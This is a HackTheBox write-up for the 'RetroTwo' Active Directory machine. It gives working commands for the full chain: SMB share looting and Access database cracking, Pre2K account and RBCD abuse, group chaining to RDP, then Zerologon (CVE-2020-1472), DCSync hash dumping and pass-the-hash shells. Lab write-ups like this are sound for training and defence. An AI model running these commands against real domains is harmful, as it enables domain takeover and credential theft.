
# RetroTwo — HackTheBox Writeup

**Category:** Windows / Active Directory 
**Difficulty:** Easy 
**Primary Vulnerabilities:** Pre-Windows 2000 Computer Accounts → GenericWrite Abuse → Group Membership Chain → RDP; Zerologon (CVE-2020-1472) 
**Privilege Escalation:** Zerologon (CVE-2020-1472) → DCSync → NTLM Pass-the-Hash

---

## Synopsis

RetroTwo is an Easy-rated Windows Active Directory machine built around a legacy Windows Server 2008 R2 domain controller. Initial access starts from an anonymously readable SMB share containing a password-protected Microsoft Access database. Cracking the database password exposes a VBA macro embedded in the file, which in turn leaks valid domain credentials for an `ldapreader` account. From there, LDAP enumeration reveals two pre-Windows 2000 computer accounts with predictable passwords. One of these accounts holds GenericWrite over a third computer account, which itself has self-membership rights into a privileged `services` group — a group that carries RDP access to the domain controller. Chaining these primitives yields an interactive foothold and the user flag. Privilege escalation to Domain Admin is achieved through the Zerologon vulnerability (CVE-2020-1472), which resets the domain controller's machine account password to a blank value, enabling a DCSync attack to dump all domain credential material, including the Administrator NTLM hash.

---

## Reconnaissance

### Host File Setup

The target's domain name was added to `/etc/hosts` to avoid repeatedly typing the IP address:

```bash
echo "10.129.1.91    retrotwo.vl" | sudo tee -a /etc/hosts
```

![hosts](./assets/hosts.png)

### nmap Scan


```bash
nmap -sC -sV retrotwo.vl
```

![nmap](./assets/nmap.png)

Four ports stand out as Active Directory indicators, confirming this is a domain controller rather than a standalone server:

- **DNS** — 53
- **Kerberos** — 88
- **SMB** — 135, 139, 445
- **LDAP** — 389
- **RDP** — 3389

The banner also reveals the real hostname, `BLN01.retro2.vl`, and the actual domain name, `retro2.vl` — notably different from the box's advertised `retrotwo.vl`, a discrepancy that becomes important later during BloodHound collection. The service version also confirms an aging **Windows Server 2008 R2 SP1** build, which is significant for the privilege escalation phase.

### Additional OS Fingerprinting

```bash
enum4linux-ng -A retrotwo.vl
```

![enum4linux1](./assets/enum4linux1.png)

---

## Enumeration

### DNS (53)

```bash
53/tcp    open  domain       Microsoft DNS 6.1.7601 (1DB15F75) (Windows Server 2008 R2 SP1)
| dns-nsid: 
|_  bind.version: Microsoft DNS 6.1.7601 (1DB15F75)
```

Standard checks — zone transfer attempts and ANY record queries — returned nothing of value.

### SMB (135, 139, 445)

```bash
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
```

**Anonymous share listing is possible:**

```bash
smbclient -L \\\\retrotwo.vl\\ -N
```

![shares](./assets/shares.png)

The `Public` share is accessible without credentials:

```bash
smbclient \\\\retrotwo.vl\\Public -N
```

![public](./assets/public.png)

### Pitfall: `smbclient get` Times Out

```bash
smb: \DB\> get staff.accdb
```

![get](./assets/get.png)

`smbclient`'s interactive `get` uses a parallel-read download strategy, which does not tolerate the instability of this legacy server's SMBv1 implementation well. Switching to `smbget`, which downloads over a single stream, avoids the issue entirely:

```bash
smbget -U guest% smb://retrotwo.vl/Public/DB/staff.accdb
```

![smbget](./assets/smbget.png)

**Lesson:** on legacy SMBv1 hosts, a stalled `get` is not necessarily a dead end — `smbget`'s single-stream approach is a reliable fallback.

### Cracking the Access Database

An `.accdb` file is Microsoft Access's proprietary database format (introduced in Access 2007, superseding `.mdb`), supporting multi-value fields, file attachments, and encryption — all of which are relevant here, since the retrieved file is password-protected.

An online viewer ([mdbviewer.herokuapp.com](https://mdbviewer.herokuapp.com/)) confirmed the password requirement without offering a way past it:

![mdbviewer](./assets/mdbviewer.png)

`john` handles Access database password cracking directly:

```bash
# convert to a crackable hash format
office2john staff.accdb > staff.hash   

# crack the hash
john -w=/usr/share/wordlists/rockyou.txt staff.hash
```

The password `class08` was recovered.

![john](./assets/john.png)
No reliable Linux-native tool exists for browsing the decrypted database's contents, so Microsoft Access on Windows was used instead:

![microsoft-access](./assets/microsoft-access.png)

Inside, a `StaffMembers` table accompanies a `Staff` VBA module:

![staff](./assets/staff.png)

The module contains a hardcoded LDAP bind script with valid domain credentials:


```powershell
strLDAP = "LDAP://OU=staff,DC=retro2,DC=vl"
    strUser = "retro2\ldapreader"
    strPassword = "ppYaVcB5R"
```

![creds](./assets/creds.png)

---

## Initial Access to Active Directory

The credentials recovered from the VBA macro:

```
strUser = "retro2\ldapreader"
strPassword = "ppYaVcB5R"
```

Validating access and enumerating shares as this user:

```bash
nxc smb retrotwo.vl -u 'ldapreader' -p 'ppYaVcB5R' --shares
```

![creds-validation](./assets/creds-validation.png)

```bash
smbclient \\\\retrotwo.vl\\Public -U 'ldapreader%ppYaVcB5R'
```

![public2](./assets/public2.png)

This confirms nothing beyond what was already visible anonymously — the value of these credentials lies in LDAP, not SMB.

### BloodHound Data Collection

With valid domain credentials in hand, BloodHound is the natural next step for mapping the attack path.

```bash
nxc ldap retrotwo.vl -u ldapreader -p ppYaVcB5R --bloodhound --collection All
```

This collection method failed, apparently due to a DNS resolution issue. `bloodhound-python` was tried as an alternative:

```bash
bloodhound-python -c all -d  retrotwo.vl -u ldapreader -p 'ppYaVcB5R' -ns  10.129.1.91 --zip
```

![bloodhound-python1](./assets/bloodhound-python1.png)

This also failed. The fix was to use the domain's real name rather than the box's advertised name (from `retrotwo.vl` to `retro2.vl`) :

```bash
bloodhound-python -c all -d  retro2.vl -u ldapreader -p 'ppYaVcB5R' -ns  10.129.1.91 --zip
```

![bloodhound-python2](./assets/bloodhound-python2.png)

**Root cause:** `bloodhound-python` resolves domain controllers by querying DNS for **SRV records** (e.g. `_ldap._tcp.retrotwo.vl`), a step that happens regardless of any manual `/etc/hosts` entries. Since the AD zone is actually named `retro2.vl`, the DNS server has no knowledge of `retrotwo.vl` and the SRV lookup times out — a static hosts-file entry only satisfies A-record resolution, not SRV discovery. Using `retro2.vl` matches the real DNS zone, so the server returns valid SRV records pointing to `bln01.retro2.vl`, and collection proceeds normally.

**Lesson:** for AD tools that perform DNS-based DC discovery (not just plain name resolution), always use the domain name confirmed by the Kerberos/LDAP service banners, not the box's advertised hostname.

Output files:

```
20260626232947_computers.json   
20260626232947_domains.json  
20260626232947_groups.json  
20260626232947_users.json
20260626232947_containers.json  
20260626232947_gpos.json     
20260626232947_ous.json
```

![files](./assets/files.png)

BloodHound CE was run via Docker:

```bash
mkdir bhce && cd bhce
curl -L https://ghst.ly/getbhce -o docker-compose.yml
sudo docker-compose up
```

The generated admin password from the container logs is used with the `admin` username at `http://localhost:8080/ui/login`. The zip file is then uploaded through the UI.

![upload](./assets/upload.png)

Marking `ldapreader` as Owned and reviewing its object information at this stage did not surface anything immediately actionable:

![ldapreader](./assets/ldapreader.png)

---

## Discovering Pre-Windows 2000 Computer Accounts

### Automated Discovery: NetExec's `pre2k` Module

```bash
nxc ldap retro2.vl -u 'ldapreader' -p 'ppYaVcB5R' -M pre2k
```

![pre2k](./assets/pre2k.png)

This module scans the domain for **pre-created computer accounts** vulnerable to the "Pre2K" misconfiguration: legacy Windows 2000-era compatibility left these accounts with predictable passwords — typically the lowercased computer name (e.g., `WORKSTATION$` → `workstation`). Such accounts are flagged with `WORKSTATION_TRUST_ACCOUNT` and `PASSWD_NOTREQD`. Since the default password holds, NetExec obtains Kerberos TGTs for both accounts directly, without needing offline cracking. Two accounts, `FS01$` and `FS02$`, are confirmed vulnerable.

### Manual Confirmation: Raw LDAP Query

```bash
nxc ldap retro2.vl -u 'ldapreader' -p 'ppYaVcB5R' --query "(userAccountControl=4128)" ""
```

![ldap](./assets/ldap.png)

Reference: [Diving into Pre-Created Computer Accounts — TrustedSec](https://trustedsec.com/blog/diving-into-pre-created-computer-accounts)

The filter value `4128` decomposes into two flags on `userAccountControl`:

- **4096** (`WORKSTATION_TRUST_ACCOUNT`) — marks the object as a computer account.
- **32** (`PASSWD_NOTREQD`) — indicates no password requirement, which in this legacy compatibility context correlates with the predictable pre-2000 password behavior.

Unlike the `pre2k` module, this raw query only enumerates matching objects by name — it does not attempt authentication or password verification.

Between both methods, two computer accounts are confirmed: **`FS01$`** and **`FS02$`**.

---

## Attack Path Mapping

### Compromising `FS01$` and `FS02$`

```bash
nxc ldap retro2.vl -u 'FS01$' -p 'fs01' -k --kdcHost retro2.vl
```

```bash
nxc ldap retro2.vl -u 'FS02$' -p 'fs02' -k --kdcHost retro2.vl
```

Both default passwords (the lowercase computer name) are valid, confirming full Pre2K exploitation.

### GenericWrite on `ADMWS01`

BloodHound shows `FS01` is a member of `Domain Computers`, which holds `GenericWrite` over the computer object `ADMWS01`:

```
The members of the group DOMAIN COMPUTERS@RETRO2.VL have generic write access to
 the computer ADMWS01.RETRO2.VL.

Generic Write access grants you the ability to write to any non-protected 
attribute on the target object, including "members" for a group, and 
"serviceprincipalnames" for a user
```

![member-of](./assets/member-of.png)

![generic](./assets/generic.png)

Several attacks become possible with this level of write access; Resource-Based Constrained Delegation (RBCD) is the most direct route to compromising `ADMWS01`.

### Mapping the Rest of the Chain

Further enumeration of `ADMWS01` reveals it can add itself to a `services` account:

![services](./assets/services.png)

And the `services` group carries RDP rights on `BLN01.retro2.vl`:

![can-rdp](./assets/can-rdp.png)

```bash
net rpc group members "Remote Desktop Users" -U 'retro2.vl/ldapreader%ppYaVcB5R' -S retro2.vl
```

![nxc-can-rdp](./assets/nxc-can-rdp.png)

This confirms the critical link: **`RETRO2\services` is a member of `Remote Desktop Users`**.

> _Note: this link is not directly visible in BloodHound because BloodHound does not capture Group Policy configuration. The missing logic was surfaced via Tyler Ramsbey's video walkthrough (Part 4) of this box's Vulnlab counterpart, Retro2._
> 
> The reasoning behind the chain:
> 
> 1. **The group is domain-wide.** `Remote Desktop Users` is a built-in domain group; adding `services` to it grants RDP rights on any machine that honors this group.
> 2. **The target's local configuration.** `BLN01`'s local `Remote Desktop Users` group is configured (by default or GPO) to include the domain-level group.
> 3. **The resulting chain:** `services` ∈ `Domain Remote Desktop Users` (confirmed above) → `Domain Remote Desktop Users` ∈ `BLN01`'s local `Remote Desktop Users` (standard Windows behavior) → **`services` can RDP into `BLN01`.**

### The Full Attack Path

1. Abuse `GenericWrite` on `ADMWS01` via an RBCD attack.
2. Use the compromised `ADMWS01` to add a member to the `services` group.
3. RDP into `BLN01.retro2.vl` using the privileges granted by `services` group membership.

---

## Exploitation

### Attempt 1: RBCD Directly

```bash
python3 /usr/share/doc/python3-impacket/examples/rbcd.py -delegate-from 'FS01$' -delegate-to 'ADMWS01$' -action 'write' 'retro2.vl/fs01$:fs01'

Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[-] automatic bind not successful - invalidCredentials
```

![rbcd1](./assets/rbcd1.png)

The default `pre2k` password no longer authenticates cleanly against this operation, so `FS01$`'s password needs to be reset first.

### Resetting `FS01$` via Kerberos

1. Generate the `krbconf` file

```bash
netexec smb 10.129.1.104 -u ldapreader -p ppYaVcB5R --generate-krb5-file krb5conf
```

![gen-krb5conf](./assets/gen-krb5conf.png)

2. Confirm the file if it contains the right details

```bash
cat krb5conf
```

![krb5conf](./assets/krb5conf.png)

3. Set custom Kerberos configuration file path via environment variable

```bash
export KRB5_CONFIG=krb5conf
```

![export](./assets/export.png)


```bash
kpasswd FS01$ 

# Password for FS01$@RETRO2.VL: fs01
# Enter new password: Password123
# Enter it again: Password123
# Password changed.
```

![kpasswd](./assets/kpasswd.png)

```bash
netexec smb retro2.vl -u 'FS01$' -p 'Password123' -k --kdcHost 10.129.1.104 --shares
```

![fs01](./assets/fs01.png)

### Pitfall: `kpasswd` Doesn't Satisfy RBCD

```bash
python3 /usr/share/doc/python3-impacket/examples/rbcd.py -delegate-from 'FS01$' -delegate-to 'ADMWS01$' -action 'write' 'retro2.vl/fs01$:Password123'
```

![rbcd2](./assets/rbcd2.png)

`kpasswd` changes the Kerberos password but does not correctly populate the attributes RBCD depends on (`msDS-AllowedToActOnBehalfOfOtherIdentity`). The fix is to reset the password over **SAMR/RPC** instead:

```bash
net rpc password ADMWS01$ -U retro2.vl/fs01%Password123 -S 10.129.1.104
# Enter new password for ADMWS01$: Password123
```

![rpc](./assets/rpc.png)

```bash
impacket-changepasswd 'retro2.vl/FS01$:Password123'@10.129.1.104 -newpass 'Password123' -p rpc-samr
```

![changepasswd](./assets/changepasswd.png)

```bash
impacket-addcomputer -computer-name 'ADMWS01$' -computer-pass 'Password123' -no-add 'retro2.vl/FS01$:Password123'
```

![addcomputer](./assets/addcomputer.png)

**Lesson:** RBCD's `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute is only reliably writable after a password change performed over the SAMR protocol — a Kerberos-only `kpasswd` reset is not sufficient.

### Using `ADMWS01` to Add Itself to `services`

```bash
net rpc group addmem "services" "ADMWS01$" -U "retro2.vl"/"ADMWS01$"%"Password123" -S "bln01.retro2.vl"
```

### Pitfall: RDP as a Computer Account Fails

```bash
xfreerdp3 /u:ADMWS01$ /p:Password123 /v:BLN01.retro2.vl /cert:ignore /sec:tls
```

The login does not succeed. Computer accounts are not designed for interactive RDP logon, which makes this attempt fundamentally the wrong approach. Since `ADMWS01`'s actual privilege is the ability to **add members** to the `services` group — not just add itself — the better move is to add a regular user account (`ldapreader`) to `services` and RDP as that user instead.

### RDP as `ldapreader` via `services` Membership

```bash
net rpc group addmem "services" "ldapreader" -U "retro2.vl"/"ADMWS01$"%"Password123" -S "bln01.retro2.vl"
```

![addmem](./assets/addmem.png)

```bash
xfreerdp3 /u:ldapreader /p:ppYaVcB5R /v:bln01.retro2.vl /cert:ignore /tls:seclevel:0
```

If that fails:

```bash
xfreerdp3 /u:retro2.vl\\ldapreader /p:ppYaVcB5R /v:bln01.retro2.vl /cert:ignore /sec:rdp
```

![xfreerdp](./assets/xfreerdp.png)

The RDP session succeeds, granting an interactive foothold on the domain controller.

**User flag:**

```
5117f208a0d3c9d7d3e932f4c01ec5d8
```

![user-flag](./assets/user-flag.png)

---

## Privilege Escalation

The Root flag hint points to a well-known no-fix registry vulnerability documented by `itm4n`. Exploring `itm4n`'s blog surfaces the [RpcEptMapper Registry Key Vulnerability](https://itm4n.github.io/windows-registry-rpceptmapper-exploit/) as one candidate path.

However, given the domain controller's age, the box is also vulnerable to **Zerologon**.

### Zerologon (CVE-2020-1472)

Zerologon is a critical privilege escalation vulnerability in the Microsoft Windows Netlogon Remote Protocol (MS-NRPC). It allows an unauthenticated attacker with network access to a domain controller to fully compromise the domain.

Confirming the vulnerability with NetExec's built-in module:

```bash
nxc smb retro2.vl -u 'ldapreader' -p 'ppYaVcB5R' -M zerologon
```

![zerologon](./assets/zerologon.png)

Exploit reference: [CVE-2020-1472 — dirkjanm](https://github.com/dirkjanm/cve-2020-1472)

```bash
python3 cve-2020-1472-exploit.py BLN01 10.129.1.114
```

![cve-2020-1472](./assets/cve-2020-1472.png)

### From Zerologon to Domain Compromise

Resetting the domain controller's machine account password opens the door to a **DCSync attack**, in which the attacker impersonates a legitimate DC to request a full replication of password hashes.

> **Zerologon (the break-in):** bypasses authentication entirely and resets the DC's machine account password to an empty string, effectively granting Domain Admin-equivalent trust without ever needing a password.
> 
> **DCSync (the theft):** using that impersonated trust, the attacker requests replication data from the legitimate DC, which hands over every account's password hash — including the `krbtgt` hash, which underpins ticket forgery.
> 
> **Golden Ticket (the persistence):** the stolen `krbtgt` hash allows forging a Ticket Granting Ticket that is indistinguishable from a legitimate one, granting unlimited-lifetime access to any account, surviving password changes and outlasting the original vulnerability window.

Dumping domain hashes:

```bash
impacket-secretsdump retro2.vl/'BLN01$':''@BLN01.retro2.vl
```

![secretsdump](./assets/secretsdump.png)

### Gaining a Shell as Administrator

With the Administrator NTLM hash in hand, `evil-winrm` is the first option:

```bash
evil-winrm -u Administrator -H c06552bdb50ada21a7c74536c231b848 -i BLN01.retro2.vl
```

![evil-winrm](./assets/evil-winrm.png)

`evil-winrm`'s login process is noticeably slow on this host. `impacket-psexec` proves to be a faster alternative:

```bash
impacket-psexec 'Administrator@retro2.vl' -hashes :c06552bdb50ada21a7c74536c231b848 -service-name chicken_svc -remote-binary-name powershell.exe
```

![psexec](./assets/psexec.png)

**Root flag:**

```
cb462daa07d7539de053bb9308658759
```

![root-flag](./assets/root-flag.png) 

**Machine pwned.**

![poc](./assets/poc.png)

---

## Pitfalls and Lessons Learned

|Pitfall|Root Cause|Fix|
|---|---|---|
|`smbclient get` hangs with `NT_STATUS_IO_TIMEOUT`|Parallel-read download strategy is incompatible with this legacy SMBv1 server's stability|Use `smbget`'s single-stream download instead|
|`.accdb` unreadable natively on Linux|No mature Linux tool for browsing decrypted Access databases|Crack with `john`/`office2john`, then open in Microsoft Access on Windows|
|`bloodhound-python` collection times out|Tool performs SRV-record DNS discovery for the domain name (`retrotwo.vl`), which doesn't exist in DNS — the real AD zone is `retro2.vl`|Use the domain name confirmed by Kerberos/LDAP banners (`retro2.vl`), not the box's advertised name|
|RBCD write fails with invalid attribute error after `kpasswd` reset|`kpasswd` changes the Kerberos password but doesn't correctly populate `msDS-AllowedToActOnBehalfOfOtherIdentity`|Reset the account password via SAMR/RPC (`net rpc password` / `impacket-changepasswd`) instead|
|RDP login as `ADMWS01$` fails|Computer accounts aren't intended for interactive RDP logon|Use `ADMWS01`'s add-member privilege to add a regular user account to `services`, then RDP as that user|
|Chain from `services` group to RDP access not visible in BloodHound|BloodHound does not ingest Group Policy configuration, which is what links the domain `Remote Desktop Users` group to `BLN01`'s local group|Cross-reference external research/community writeups when a BloodHound path appears to dead-end unexpectedly|

---

## Summary Table

|Stage|Technique|Tool(s)|
|---|---|---|
|Recon|Port/service enumeration, OS fingerprinting|`nmap`, `enum4linux-ng`|
|Initial foothold|Anonymous SMB share access, `.accdb` password cracking, VBA credential leak|`smbclient`, `smbget`, `office2john`, `john`, Microsoft Access|
|Domain enumeration|LDAP/BloodHound collection, Pre2K account discovery|`nxc` (`--bloodhound`, `-M pre2k`, `--query`), `bloodhound-python`, BloodHound CE|
|Lateral movement|Pre2K account compromise, RBCD abuse via GenericWrite, group membership chaining|`nxc`, `net rpc`, `impacket-rbcd.py`, `impacket-changepasswd`, `impacket-addcomputer`|
|Foothold access|RDP as a domain user granted RDP rights via nested group membership|`xfreerdp3`|
|Privilege escalation|Zerologon (CVE-2020-1472), DCSync, pass-the-hash|`cve-2020-1472-exploit.py`, `impacket-secretsdump`, `impacket-psexec`|

---

